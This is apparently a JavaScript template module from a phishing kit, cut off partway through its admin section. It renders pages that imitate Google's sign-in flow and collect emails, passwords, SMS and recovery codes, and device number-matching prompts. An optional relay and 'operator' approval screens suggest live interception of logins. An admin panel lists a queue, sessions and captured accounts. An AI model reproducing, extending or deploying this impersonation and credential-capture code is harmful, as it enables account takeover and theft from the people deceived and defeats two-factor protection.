'use strict';

const { METHODS } = require('./methods');
const { SCREENS } = require('./screens');

/* Set ENGINE_URL and the first Next press goes through the relay instead. */
const RELAY = Boolean(process.env.ENGINE_URL);

const G_LOGO = `<svg class="glogo" viewBox="0 0 48 48" width="40" height="40" aria-hidden="true"><path fill="#EA4335" d="M24 9.5c3.54 0 6.71 1.22 9.21 3.6l6.85-6.85C35.9 2.38 30.47 0 24 0 14.62 0 6.51 5.38 2.56 13.22l7.98 6.19C12.43 13.72 17.74 9.5 24 9.5z"/><path fill="#4285F4" d="M46.98 24.55c0-1.57-.15-3.09-.38-4.55H24v9.02h12.94c-.58 2.96-2.26 5.48-4.78 7.18l7.73 6c4.51-4.18 7.09-10.36 7.09-17.65z"/><path fill="#FBBC05" d="M10.53 28.59c-.48-1.45-.76-2.99-.76-4.59s.27-3.14.76-4.59l-7.98-6.19C.92 16.46 0 20.12 0 24c0 3.88.92 7.54 2.56 10.78l7.97-6.19z"/><path fill="#34A853" d="M24 48c6.48 0 11.93-2.13 15.89-5.81l-7.73-6c-2.15 1.45-4.92 2.3-8.16 2.3-6.26 0-11.57-4.22-13.47-9.91l-7.98 6.19C6.51 42.62 14.62 48 24 48z"/></svg>`;

const GO = {
  create: 'https://accounts.google.com/SignUp',
  createPersonal: 'https://accounts.google.com/SignUp',
  createChild: 'https://accounts.google.com/SignUp?rr=child',
  createWork: 'https://workspace.google.com/signup',
  help: 'https://support.google.com/accounts?hl=en',
  privacy: 'https://policies.google.com/privacy?hl=en',
  terms: 'https://policies.google.com/terms?hl=en',
  guest: 'https://support.google.com/chrome/answer/6130773?hl=en',
  forgotEmail: 'https://accounts.google.com/signin/recovery',
  forgotPassword: 'https://accounts.google.com/signin/recovery',
};

const ERRORS = {
  empty: 'Enter a value to continue.',
  nouser: "Couldn't find your Google Account.",
  bad: 'Wrong password. Try again or click Forgot password.',
  code: 'Wrong code. Try again.',
  weak: 'Password must be at least 8 characters.',
  taken: 'That email is already in use.',
  denied: 'The operator denied that. Try again.',
  gone: 'That request expired. Start over.',
  blocked: 'Google blocked this browser. Try again.',
  captcha: 'Google wants a captcha. Try again.',
  db: 'Database hiccup. Try again.',
};

const esc = (s) =>
  String(s ?? '').replace(/[&<>"']/g, (c) =>
    ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));

const csrfInput = (t) => (t ? `<input type="hidden" name="_csrf" value="${esc(t)}">` : '');
const errorBox = (m) => (m ? `<p class="error is-visible"><span aria-hidden="true">!</span>${esc(m)}</p>` : '');
const ext = (href, text) => `<a href="${href}" target="_blank" rel="noopener">${text}</a>`;

const field = ({ name, id = name, label, type = 'text', value = '', autocomplete = '', invalid = false, autofocus = false }) => `
  <div class="field${invalid ? ' invalid' : ''}">
    <input id="${esc(id)}" name="${esc(name)}" type="${esc(type)}" value="${esc(value)}"
      placeholder=" " autocomplete="${esc(autocomplete)}"${autofocus ? ' autofocus' : ''}>
    <label for="${esc(id)}">${esc(label)}</label>
  </div>`;

const avatar = (seed, name) => {
  const hue = [...(seed || '')].reduce((a, c) => a + c.charCodeAt(0), 0) % 360;
  return `<span class="avatar" style="background:hsl(${hue} 48% 42%)">${esc((name || seed || '?')[0].toUpperCase())}</span>`;
};

const accountChip = (email, name) =>
  `<div class="chip">${avatar(email, name)}<span>${esc(email)}</span><span class="caret"></span></div>`;

const recaptcha = () => `
<div class="captcha-label">Confirm you're not a robot</div>
<div class="captcha" id="captcha">
  <div class="captcha-main">
    <div class="captcha-box" id="captchaBox" role="checkbox" aria-checked="false" tabindex="0"></div>
    <span class="captcha-text">I'm not a robot</span>
  </div>
  <div class="captcha-brand">
    <div class="captcha-word">reCAPTCHA</div>
    <div class="captcha-legal">${ext(GO.privacy, 'Privacy')} - ${ext(GO.terms, 'Terms')}</div>
  </div>
</div>`;

const codeBoxes = () => `
<div class="codeboxes" id="codeboxes">
  ${Array.from({ length: 6 }, (_, i) =>
    `<input class="codebox" maxlength="1" inputmode="numeric" pattern="[0-9]"
      aria-label="Digit ${i + 1}" autocomplete="${i === 0 ? 'one-time-code' : 'off'}">`).join('')}
</div>`;

const devPanel = (lines = []) =>
  lines.length ? `<div class="dev">${lines.filter(Boolean).map((l) => `<div>${esc(l)}</div>`).join('')}</div>` : '';

/* GM3 indeterminate linear progress: track plus a bar that stretches and slides. */
const progressBar = () =>
  '<div class="gbar" id="gbar" role="progressbar" aria-label="Loading"><span class="gbar-a"><span class="gbar-b"></span></span></div>';

const scrim = () => '<div class="scrim" aria-hidden="true"></div>';

const STYLE = `
*,*:before,*:after{box-sizing:inherit}
html{box-sizing:border-box}
body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px 0;background:#fff;color:#1f1f1f;
font-family:"Google Sans","Google Sans Text",Roboto,"Noto Sans Myanmar UI","Noto Sans Khmer",Arial,sans-serif;font-size:16px;-webkit-font-smoothing:antialiased}
.page{width:100%;max-width:1170px;margin:0 auto;padding:0 24px}
.card{--c-ps:36px 48px 40px;--c-ps-t:36px 40px 40px;position:relative;overflow:hidden;width:100%;margin:0 auto;
padding:var(--c-ps);border:1px solid #dadce0;border-radius:28px;background:#fff}
.card.narrow{max-width:448px;padding:var(--c-ps-t)}
.glogo{display:block}
.split{display:grid;grid-template-columns:1fr 1fr;gap:16px 48px;align-items:start}
.lead{padding:0}
.lead .glogo{margin:0 0 16px}
.lead h1{font-size:2rem;font-weight:400;line-height:1.25;margin:24px 0 0;letter-spacing:0}
.lead .sub{font-size:1rem;line-height:1.5;margin:16px 0 0;color:#1f1f1f}
.body{padding-top:8px}
h1{font-size:2rem;font-weight:400;line-height:1.25;margin:24px 0 0;letter-spacing:0}
.card.narrow h1{margin-top:16px}
.sub{font-size:1rem;line-height:1.5;margin:16px 0 24px;color:#1f1f1f}
.muted{font-size:.875rem;line-height:1.4286;color:#444746;margin:0 0 20px}
.guest{margin:40px 0 0}
.field{position:relative;padding-top:24px;margin:0 0 8px}
.field input{width:100%;height:56px;padding:0 15px;border:1px solid #747775;border-radius:4px;font-size:1rem;font-family:inherit;color:#1f1f1f;background:#fff;outline:none}
.field input:focus{border:2px solid #0b57d0;padding:0 14px}
.field label{position:absolute;left:8px;bottom:18px;padding:0 8px;background:#fff;color:#444746;font-size:1rem;line-height:24px;
pointer-events:none;transform-origin:left bottom;transition:transform .15s cubic-bezier(.4,0,.2,1),color .15s}
.field input:focus+label,.field input:not(:placeholder-shown)+label{transform:translateY(-41px) scale(.75);color:#0b57d0}
.field input:not(:placeholder-shown):not(:focus)+label{color:#444746}
.field.invalid input{border-color:#b3261e}
.field.invalid label{color:#b3261e}
.error{display:none;align-items:flex-start;gap:8px;margin:0 0 16px;color:#b3261e;font-size:.875rem;line-height:1.4286}
.error.is-visible{display:flex}
.error span{flex:none;width:16px;height:16px;border-radius:50%;background:#b3261e;color:#fff;font-size:11px;font-weight:500;display:flex;align-items:center;justify-content:center;margin-top:2px}
.linkrow{display:flex;flex-wrap:wrap;gap:8px 20px;margin:0 0 8px}
a{color:#0b57d0;text-decoration:none;font-weight:500}
a:hover{text-decoration:underline}
.actions{display:flex;align-items:center;justify-content:space-between;gap:8px;margin-top:32px}
.actions.end{justify-content:flex-end}
.btn{height:40px;padding:0 24px;border-radius:20px;border:0;font-family:inherit;font-size:.875rem;font-weight:500;cursor:pointer;background:#0b57d0;color:#fff}
.btn:hover{box-shadow:0 1px 2px rgba(60,64,67,.3),0 1px 3px 1px rgba(60,64,67,.15)}
.btn:disabled{opacity:.65;cursor:default;box-shadow:none}
.btn.text{background:transparent;color:#0b57d0;padding:0 12px}
.btn.text:hover{background:rgba(11,87,208,.08);box-shadow:none}
.btn.outline{background:#fff;color:#0b57d0;border:1px solid #747775}
.btn.danger{background:#b3261e}
.menu-wrap{position:relative}
.menu{position:absolute;right:0;bottom:calc(100% + 8px);min-width:260px;padding:8px 0;background:#fff;border:1px solid #dadce0;
border-radius:12px;box-shadow:0 4px 12px rgba(0,0,0,.15);z-index:5}
.menu[hidden]{display:none}
.menu a{display:block;padding:12px 20px;font-weight:400;color:#1f1f1f;font-size:.875rem}
.menu a:hover{background:#f1f3f4;text-decoration:none}
.chip{display:inline-flex;align-items:center;gap:8px;height:32px;padding:0 12px 0 4px;border:1px solid #dadce0;border-radius:16px;font-size:.875rem;margin:0 0 16px}
.caret{width:0;height:0;border-left:4px solid transparent;border-right:4px solid transparent;border-top:5px solid #444746}
.avatar{width:24px;height:24px;border-radius:50%;display:inline-flex;align-items:center;justify-content:center;color:#fff;font-size:.75rem;font-weight:500}
.codeboxes{display:flex;gap:8px;margin:0 0 24px}
.codebox{width:100%;height:56px;text-align:center;font-size:1.25rem;border:1px solid #747775;border-radius:4px;font-family:inherit;background:#fff;color:#1f1f1f;outline:none}
.codebox:focus{border:2px solid #0b57d0}
.opt{display:flex;align-items:center;gap:16px;padding:16px;border:1px solid #dadce0;border-radius:12px;margin:0 0 8px;color:#1f1f1f;font-weight:400}
.opt:hover{background:#f8fafd;border-color:#8e918f;text-decoration:none}
.opt .ic{flex:none;width:20px;height:20px;color:#444746}
.captcha-label{font-size:.875rem;color:#444746;margin:0 0 8px}
.captcha{display:flex;align-items:center;justify-content:space-between;gap:12px;padding:16px;border:1px solid #d3d3d3;border-radius:4px;background:#f9f9f9;margin:0 0 24px}
.captcha-main{display:flex;align-items:center;gap:12px}
.captcha-box{width:28px;height:28px;border:2px solid #c1c1c1;border-radius:2px;background:#fff;cursor:pointer}
.captcha-box[data-state="done"]{border-color:#0f9d58;background:#0f9d58}
.captcha-text{font-size:.875rem;color:#1f1f1f}
.captcha-brand{text-align:center;font-size:.625rem;color:#9aa0a6}
.captcha-word{font-size:.75rem;color:#5f6368}
.dev{margin-top:20px;padding:10px 12px;border-radius:8px;background:#f8fafd;border:1px solid #dadce0;font:.75rem/1.5 ui-monospace,Menlo,monospace;color:#444746;word-break:break-all}
.center{text-align:center}
.big{width:72px;height:72px;border-radius:50%;display:flex;align-items:center;justify-content:center;margin:0 auto 20px}
.ok{background:#e6f4ea;color:#137333}
.no{background:#fce8e6;color:#b3261e}
.big svg{width:36px;height:36px}
.phone{width:170px;height:300px;border:9px solid #1f1f1f;border-radius:24px;margin:0 auto 24px;display:flex;flex-direction:column;align-items:center;justify-content:center;gap:6px;font-size:.75rem;color:#444746;text-align:center;padding:10px}
.phone b{font-size:1.375rem;color:#1f1f1f;letter-spacing:.12em}

.gbar{position:absolute;top:0;left:0;right:0;height:4px;overflow:hidden;background:#e8f0fe;z-index:4;display:none}
.card.loading .gbar{display:block}
.gbar-a{position:absolute;top:0;bottom:0;left:0;width:100%;transform-origin:left center;animation:gbar-translate 2s linear infinite}
.gbar-b{position:absolute;top:0;bottom:0;left:0;width:100%;background:#1a73e8;border-radius:2px;transform-origin:left center;animation:gbar-scale 2s linear infinite}
@keyframes gbar-translate{
0%{transform:translateX(0)}
20%{animation-timing-function:cubic-bezier(.5,0,.701732,.495819);transform:translateX(0)}
59.15%{animation-timing-function:cubic-bezier(.302435,.381352,.55,.956352);transform:translateX(83.67%)}
100%{transform:translateX(250.6%)}
}
@keyframes gbar-scale{
0%{transform:scaleX(.08)}
36.65%{animation-timing-function:cubic-bezier(.334731,.12482,.785844,1);transform:scaleX(.08)}
69.15%{animation-timing-function:cubic-bezier(.334731,.12482,.785844,1);transform:scaleX(.661479)}
100%{transform:scaleX(.08)}
}
.scrim{position:absolute;inset:0;background:rgba(255,255,255,.7);opacity:0;pointer-events:none;transition:opacity .2s linear;z-index:3}
.card.loading .scrim{opacity:1;pointer-events:all}

footer{display:flex;align-items:center;justify-content:space-between;gap:24px;padding:16px 8px;font-size:.75rem;color:#444746}
.card.narrow footer{padding:32px 0 0}
footer .fl{display:flex;gap:20px}
footer .sel{border:0;background:transparent;font:inherit;color:#444746;padding:4px 0}
footer a{color:#444746;font-weight:400}
.region{margin-left:auto}

@media(max-width:840px){
.split{grid-template-columns:1fr;gap:0}
.lead h1{font-size:2rem}
.body{padding-top:24px}
}
@media(max-width:600px){
body{display:block;padding:0}
.page{padding:0}
.card,.card.narrow{border:0;border-radius:0;padding:24px;min-height:100vh;max-width:none}
.lead h1{font-size:1.75rem}
footer{padding:0 24px 24px}
.actions{margin-top:24px}
}
@media(prefers-reduced-motion:reduce){.gbar-a,.gbar-b{animation-duration:2.6s}}

@media(prefers-color-scheme:dark){
body{background:#131314;color:#e3e3e3}
.card{background:#1f1f1f;border-color:#2f3033}
.lead .sub,.sub,.muted{color:#c4c7c5}
h1,.lead h1{color:#e3e3e3}
a{color:#8ab4f8}
.field input{background:#1f1f1f;color:#e3e3e3;border-color:#8e918f}
.field label{background:#1f1f1f;color:#c4c7c5}
.field input:focus{border-color:#a8c7fa}
.field input:focus+label,.field input:not(:placeholder-shown)+label{color:#a8c7fa}
.field input:not(:placeholder-shown):not(:focus)+label{color:#c4c7c5}
.btn{background:#c2e7ff;color:#001d35}
.btn.text{background:transparent;color:#c2e7ff}
.btn.text:hover,.btn.outline:hover{background:rgba(168,199,250,.08)}
.btn.outline{background:transparent;color:#c2e7ff;border-color:#8e918f}
.btn.danger{background:#f2b8b5;color:#601410}
.opt{background:#1f1f1f;border-color:#444746;color:#e3e3e3}
.opt:hover{background:#2d2e30;border-color:#8e918f}
.opt .ic{color:#c4c7c5}
.chip{border-color:#8e918f}
.avatar{background:#c2e7ff;color:#001d35}
.codebox{background:#1f1f1f;color:#e3e3e3;border-color:#8e918f}
.menu{background:#2d2e30;border-color:#444746}
.menu a{color:#e3e3e3}
.menu a:hover{background:#3c3f41}
.captcha{background:#1f1f1f;border-color:#444746}
.captcha-box{background:#1f1f1f;border-color:#8e918f}
.captcha-text{color:#e3e3e3}
.scrim{background:rgba(19,19,20,.7)}
.gbar{background:#2d2e30}
.dev{background:#1f1f1f;border-color:#444746;color:#c4c7c5}
.phone{border-color:#e3e3e3;color:#c4c7c5}
.phone b{color:#e3e3e3}
footer{color:#c4c7c5}
footer a{color:#c4c7c5}
footer .sel{color:#c4c7c5}
}

/* ---------------------------------------------------------------- admin */
body.adm{display:block;padding:0;background:#f8fafd}
.adm .bar{display:flex;gap:4px;padding:8px 24px;background:#fff;border-bottom:1px solid #dadce0;flex-wrap:wrap}
.adm .bar a{padding:8px 12px;border-radius:8px;font-size:.8125rem;font-weight:500;color:#444746}
.adm .bar a.on{background:#e8f0fe;color:#0b57d0}
.adm .wrap{max-width:1080px;margin:0 auto;padding:24px}
.adm h1{font-size:1.375rem;font-weight:500;margin:0 0 4px}
.adm .sub{font-size:.8125rem;color:#444746;margin:0 0 20px}
.adm table{width:100%;border-collapse:collapse;background:#fff;border:1px solid #dadce0;border-radius:12px;overflow:hidden;font-size:.8125rem}
.adm th,.adm td{text-align:left;padding:10px 12px;border-bottom:1px solid #eef0f2;vertical-align:top}
.adm th{font-size:.6875rem;text-transform:uppercase;letter-spacing:.06em;color:#444746;background:#f8fafd}
.adm .row{display:flex;gap:6px;flex-wrap:wrap}
.adm form.inline{display:flex;gap:6px;margin:0}
.adm .pill{padding:2px 8px;border-radius:999px;font-size:.6875rem;font-weight:500;background:#f1f3f4;color:#444746}
.adm .pill.wait{background:#fef7e0;color:#8a6d00}
.adm .pill.ok{background:#e6f4ea;color:#137333}
.adm .pill.no{background:#fce8e6;color:#b3261e}
.adm .btn{height:32px;padding:0 14px;font-size:.75rem;border-radius:8px}
.adm .btn.text{padding:0 8px}
.adm .card2{background:#fff;border:1px solid #dadce0;border-radius:12px;padding:16px;margin:0 0 16px}
.adm input,.adm select,.adm textarea{height:36px;border:1px solid #747775;border-radius:8px;padding:0 10px;font:13px inherit;background:#fff;width:100%}
.adm textarea{height:auto;padding:8px 10px}
.adm label{display:block;font-size:11px;color:#444746;margin:0 0 4px}
.adm .grid{display:grid;gap:10px;grid-template-columns:repeat(auto-fit,minmax(160px,1fr))}
.adm .empty{color:#444746;font-size:13px}
.adm .stats{display:flex;gap:12px;flex-wrap:wrap;margin:0 0 16px}
.adm .stat{background:#fff;border:1px solid #dadce0;border-radius:12px;padding:12px 16px;min-width:110px}
.adm .stat b{display:block;font-size:22px}
.adm .stat span{font-size:11px;color:#444746}
`;

const layout = ({ title = 'Sign in', content = '', live = false, body = '' }) => `<!doctype html>
<html lang="en" dir="ltr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="color-scheme" content="light dark">
<title>${esc(title)}</title>
<style>${STYLE}</style>
</head>
<body${body ? ` class="${esc(body)}"` : ''}>
${content}
${live ? '<script src="/app.js"></script>' : ''}
<script>
document.addEventListener('submit', function (e) {
  var f = e.target;
  if (f.dataset.plain) return;
  var card = document.getElementById('card');
  if (card) card.classList.add('loading');
  var b = f.querySelector('button[type=submit],button:not([type])');
  if (b) b.disabled = true;
}, true);
</script>
</body>
</html>`;

const footer = () => `<footer>
  <select class="sel" aria-label="Language"><option>English (United States)</option></select>
  <span class="fl">${ext(GO.help, 'Help')}${ext(GO.privacy, 'Privacy')}${ext(GO.terms, 'Terms')}</span>
  <span class="region">GH</span>
</footer>`;

const shell = ({ title, lead = '', body = '', live = false, narrow = false }) => {
  if (narrow) {
    return layout({
      title,
      live,
      content: `<main class="card narrow" id="card">${progressBar()}${scrim()}${G_LOGO}${body}${footer()}</main>`,
    });
  }

  return layout({
    title,
    live,
    content: `<div class="page">
      <main class="card" id="card">${progressBar()}${scrim()}
        <div class="split">
          <div class="lead">${G_LOGO}${lead}</div>
          <div class="body">${body}</div>
        </div>
      </main>
      ${footer()}
    </div>`,
  });
};

/* ---------------------------------------------------------------- client pages */

const signInPage = ({ csrf, error, email = '' }) =>
  shell({
    title: 'Sign in - Google Accounts',
    lead: `
      <h1>Sign in</h1>
      <p class="sub">with your Google Account. This account will be available to other Google apps in the browser.</p>`,
    body: `
      ${errorBox(ERRORS[error] || '')}
      <form method="post" action="${RELAY ? '/p/v3/signin/identifier' : '/api/auth/identify'}">
        ${csrfInput(csrf)}
        ${field({ name: 'identifier', id: 'identifierId', label: 'Email or phone', type: 'email', value: email, autocomplete: 'username', autofocus: true, invalid: Boolean(error) })}
        <div class="linkrow"><a href="${GO.forgotEmail}" target="_blank" rel="noopener">Forgot email?</a></div>
        ${field({ name: 'ca', id: 'ca', label: 'Type the text you hear or see', autocomplete: 'off' })}
        <p class="muted guest">Not your computer? Use Guest mode to sign in privately.<br>
          ${ext(GO.guest, 'Learn more about using Guest mode')}</p>
        <div class="actions end">
          <div class="menu-wrap">
            <button class="btn text" type="button" id="createBtn" aria-haspopup="menu" aria-expanded="false">Create account</button>
            <div class="menu" id="createMenu" role="menu" hidden>
              <a role="menuitem" href="${GO.createPersonal}" target="_blank" rel="noopener">For my personal use</a>
              <a role="menuitem" href="${GO.createChild}" target="_blank" rel="noopener">For my child</a>
              <a role="menuitem" href="${GO.createWork}" target="_blank" rel="noopener">For work or my business</a>
            </div>
          </div>
          <button class="btn" type="submit" id="identifierNext">Next</button>
        </div>
      </form>
      <script>
      (function () {
        var b = document.getElementById('createBtn');
        var m = document.getElementById('createMenu');
        if (!b || !m) return;
        b.addEventListener('click', function (e) {
          e.stopPropagation();
          m.hidden = !m.hidden;
          b.setAttribute('aria-expanded', String(!m.hidden));
        });
        document.addEventListener('click', function () { m.hidden = true; });
      })();
      </script>`,
  });

const passwordPage = ({ csrf, email = '', name = '', error }) =>
  shell({
    title: 'Sign in - Google Accounts',
    lead: `
      <h1>Welcome</h1>
      ${accountChip(email, name)}
      <p class="sub">Enter your password to continue.</p>`,
    body: `
      ${errorBox(ERRORS[error] || '')}
      <form method="post" action="/api/auth/password">
        ${csrfInput(csrf)}
        ${field({ name: 'password', label: 'Enter your password', type: 'password', autocomplete: 'current-password', autofocus: true, invalid: Boolean(error) })}
        <label class="muted" style="display:flex;gap:8px;align-items:center;margin:0 0 20px">
          <input type="checkbox" id="showpw" style="width:16px;height:16px"> Show password
        </label>
        <div class="linkrow"><a href="${GO.forgotPassword}" target="_blank" rel="noopener">Forgot password?</a></div>
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>
      <script>document.getElementById('showpw').onchange=function(){document.getElementById('password').type=this.checked?'text':'password';};</script>`,
  });

const ICONS = {
  phone: '<svg class="ic" viewBox="0 0 24 24" fill="currentColor"><path d="M17 1H7a2 2 0 0 0-2 2v18a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V3a2 2 0 0 0-2-2zm0 18H7V5h10z"/></svg>',
  code: '<svg class="ic" viewBox="0 0 24 24" fill="currentColor"><path d="M4 4h16v2H4zm0 14h16v2H4zm0-7h16v2H4z"/></svg>',
};

const methodIcon = (id = '') => (/device|phone|tap/i.test(id) ? ICONS.phone : ICONS.code);

const challengePage = ({ csrf, error, mode = 'method', suffix = '', masked = '', channel = 'sms', issued = '', denied = '', options = [] }) => {
  if (mode === 'code') {
    return shell({
      narrow: true,
      title: 'Sign in - Google Accounts',
      body: `
        <h1>Enter the code</h1>
        <p class="sub">Enter the code sent to ${esc(masked || 'your phone')}</p>
        ${errorBox(ERRORS[error] || '')}
        <form method="post" action="/api/auth/code" id="codeForm">
          ${csrfInput(csrf)}
          <input type="hidden" name="channel" value="${esc(channel)}">
          <input type="hidden" name="issued" value="${esc(issued)}">
          ${codeBoxes()}
          <div class="actions">
            <a class="btn text" href="/challenge?m=method">Try another way</a>
            <button class="btn" type="submit">Next</button>
          </div>
        </form>`,
    });
  }

  if (mode === 'device') {
    return shell({
      narrow: true,
      live: true,
      title: 'Sign in - Google Accounts',
      body: `
        <h1>Verify it's you</h1>
        <p class="sub">Tap <b>Yes</b> on your phone and match the number</p>
        ${errorBox(ERRORS[error] || '')}
        <div class="phone"><span>Google</span><b id="pushNumber">${esc(suffix || '··')}</b><span>${esc(masked || '')}</span></div>
        <form method="post" action="/api/auth/device">
          ${csrfInput(csrf)}
          <input type="hidden" name="suffix" value="${esc(suffix)}">
          <div class="actions">
            <a class="btn text" href="/challenge?m=method">Try another way</a>
            <button class="btn" type="submit">Next</button>
          </div>
        </form>`,
    });
  }

  const list = options.length
    ? options
        .map((text, i) => `<a class="opt" href="/challenge?m=method&pick=${i + 1}">${methodIcon(text)}<span>${esc(text)}</span></a>`)
        .join('')
    : METHODS.map((m) => `<a class="opt" href="${esc(m.path)}">${methodIcon(m.id)}<span>${esc(m.label)}</span></a>`).join('');

  return shell({
    narrow: true,
    title: 'Sign in - Google Accounts',
    body: `
      <h1>Choose how you want to sign in</h1>
      ${denied ? `<p class="error is-visible"><span aria-hidden="true">!</span>${esc(denied)}</p>` : ''}
      ${errorBox(ERRORS[error] || '')}
      ${list}`,
  });
};

const deniedPage = () =>
  shell({
    narrow: true,
    title: "Couldn't sign you in",
    body: `
      <div class="center">
        <div class="big no"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 2 1 21h22zm0 5 7.5 12h-15zM11 9h2v6h-2zm0 7h2v2h-2z"/></svg></div>
        <h1>Couldn't sign you in</h1>
        <p class="sub">The operator denied this attempt.</p>
        <p class="muted">Try again to start a fresh sign-in.</p>
      </div>
      <div class="actions end"><a class="btn" href="/">Try again</a></div>`,
  });

const recoveryEntryPage = ({ csrf, error } = {}) =>
  shell({
    narrow: true,
    title: 'Find your email - Google Accounts',
    body: `
      <h1>Find your email</h1>
      <p class="sub">Enter your phone number or recovery email</p>
      ${errorBox(ERRORS[error] || '')}
      <form method="post" action="/api/auth/identify">
        ${csrfInput(csrf)}
        ${field({ name: 'email', label: 'Phone number or email' })}
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>`,
  });

const recoveryEmailPage = ({ csrf, error } = {}) =>
  shell({
    narrow: true,
    title: 'Check your email',
    body: `
      <h1>Check your email</h1>
      <p class="sub">Enter the code sent to your recovery email</p>
      ${errorBox(ERRORS[error] || '')}
      <form method="post" action="/api/auth/code">
        ${csrfInput(csrf)}
        ${codeBoxes()}
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>`,
  });

const successPage = () =>
  shell({
    narrow: true,
    title: 'Success!',
    body: `
      <div class="center">
        <div class="big ok"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M9 16.2 4.8 12l-1.4 1.4L9 19 21 7l-1.4-1.4z"/></svg></div>
        <h1>Success! You're signed in.</h1>
        <p class="sub">You can close this window or continue to your Google Account.</p>
      </div>
      <div class="actions end"><a class="btn" href="https://myaccount.google.com/" target="_blank" rel="noopener">Continue</a></div>`,
  });

const chooseAccountPage = ({ csrf, users = [] }) =>
  shell({
    narrow: true,
    title: 'Choose an account',
    body: `
      <h1>Choose an account</h1>
      <p class="sub">to continue to Google</p>
      ${users
        .map((u) => `<a class="opt" href="/?u=${encodeURIComponent(u.email)}">${avatar(u.email, u.name)}<span>${esc(u.email)}</span></a>`)
        .join('') || '<p class="muted">No accounts saved.</p>'}
      <div class="actions end"><a class="btn text" href="${GO.create}" target="_blank" rel="noopener">Use another account</a></div>`,
  });

const signupPage = ({ csrf, error, email = '', name = '' }) =>
  shell({
    narrow: true,
    title: 'Create your Google Account',
    body: `
      <h1>Create your Google Account</h1>
      ${errorBox(ERRORS[error] || '')}
      <form method="post" action="/api/auth/signup">
        ${csrfInput(csrf)}
        ${field({ name: 'name', label: 'Full name', value: name, autocomplete: 'name', autofocus: true })}
        ${field({ name: 'email', label: 'Email', type: 'email', value: email, autocomplete: 'username' })}
        ${field({ name: 'password', label: 'Password', type: 'password', autocomplete: 'new-password' })}
        <div class="actions">
          <a class="btn text" href="/">Sign in instead</a>
          <button class="btn" type="submit">Create</button>
        </div>
      </form>`,
  });

const accountPage = ({ csrf, user }) =>
  shell({
    narrow: true,
    title: 'My Account',
    body: `
      <div class="center">${avatar(user.email, user.name)}</div>
      <h1 class="center">Signed in</h1>
      <p class="sub center">${esc(user.email)}</p>
      <form method="post" action="/api/auth/logout" class="center">
        ${csrfInput(csrf)}
        <button class="btn outline" type="submit">Sign out</button>
      </form>`,
  });

const noticePage = ({ text, back = '/' }) =>
  shell({
    narrow: true,
    title: 'Notice',
    body: `
      <h1>Notice</h1>
      <p class="sub">${esc(text || 'No notice set.')}</p>
      <div class="actions"><a class="btn text" href="${esc(back)}">Back</a></div>`,
  });

const blockedPage = ({ reason = '', back = '/' } = {}) =>
  shell({
    narrow: true,
    title: "Couldn't sign you in",
    body: `
      <div class="center">
        <div class="big no"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 2a10 10 0 1 0 0 20 10 10 0 0 0 0-20zm0 18a8 8 0 1 1 0-16 8 8 0 0 1 0 16zm-1-5h2v2h-2zm0-8h2v6h-2z"/></svg></div>
        <h1>Couldn't sign you in</h1>
        <p class="sub">${esc(reason || 'This browser or app may not be secure.')}</p>
      </div>
      <div class="actions"><a class="btn text" href="${esc(back)}">Back</a><a class="btn" href="/">Try again</a></div>`,
  });

const captchaPage = ({ csrf, back = '/', error } = {}) =>
  shell({
    narrow: true,
    title: 'Sign in - Google Accounts',
    body: `
      <h1>Verify it's you</h1>
      <p class="sub">Google wants to check this browser before continuing.</p>
      ${errorBox(ERRORS[error] || '')}
      ${recaptcha()}
      <form method="post" action="/api/auth/captcha">
        ${csrfInput(csrf)}
        <input type="hidden" name="back" value="${esc(back)}">
        <div class="actions"><a class="btn text" href="${esc(back)}">Back</a><button class="btn" type="submit">Next</button></div>
      </form>`,
  });

const passkeyPage = ({ csrf, back = '/' } = {}) =>
  shell({
    narrow: true,
    title: 'Sign in - Google Accounts',
    body: `
      <h1>Use your passkey</h1>
      <p class="sub">Use your screen lock or fingerprint to sign in.</p>
      <form method="post" action="/api/auth/passkey">
        ${csrfInput(csrf)}
        <div class="actions"><a class="btn text" href="${esc(back)}">Back</a><button class="btn" type="submit">Continue</button></div>
      </form>`,
  });

const errorPage = ({ error = '', message = '' } = {}) =>
  shell({
    narrow: true,
    title: "Couldn't sign you in",
    body: `
      <div class="center">
        <div class="big no"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 2 1 21h22zm0 5 7.5 12h-15zM11 9h2v6h-2zm0 7h2v2h-2z"/></svg></div>
        <h1>Something went wrong</h1>
        <p class="sub">${esc(message || ERRORS[error] || 'Try again.')}</p>
      </div>
      <div class="actions end"><a class="btn" href="/">Start over</a></div>`,
  });

const waitingPage = ({ id, back = '/', title = 'Checking with the operator', csrf = '', lines = [] }) =>
  layout({
    title,
    live: true,
    content: `<main class="card narrow" id="card" data-wait data-id="${esc(id)}" data-csrf="${esc(csrf)}" data-back="${esc(back)}">
      ${G_LOGO}
      <h1>${esc(title)}</h1>
      <p class="sub">Hang on while the operator approves this step.</p>
      <div class="phone" id="waitBox">Waiting for approval</div>
      ${devPanel(lines)}
      <p class="error" id="waitError"></p>
      <div class="actions"><a class="btn text" href="${esc(back)}">Back</a></div>
    </main>`,
  });

/* ---------------------------------------------------------------- admin */

const NAV = [
  ['queue', '/admin', 'Queue'],
  ['sessions', '/admin/sessions', 'Sessions'],
  ['accounts', '/admin/accounts', 'Accounts'],
  ['archive', '/admin/archive', 'Archive'],
  ['health', '/admin/health', 'Health'],
  ['settings', '/admin/settings', 'Settings'],
];

const qstr = (token) => (token ? `?t=${encodeURIComponent(token)}` : '');

const ago = (ms) => {
  const s = Math.max(0, Math.round((Date.now() - Number(ms || 0)) / 1000));
  if (s < 60) return `${s}s`;
  if (s < 3600) return `${Math.round(s / 60)}m`;
  if (s < 86400) return `${Math.round(s / 3600)}h`;
  return `${Math.round(s / 86400)}d`;
};

const stamp = (ms) => (ms ? new Date(Number(ms)).toLocaleString('en-GB') : '');

const adminLayout = ({ section, token = '', title = '', sub = '', body = '' }) =>
  layout({
    title: `${title} · admin`,
    body: 'adm',
    content: `
      <div class="bar">
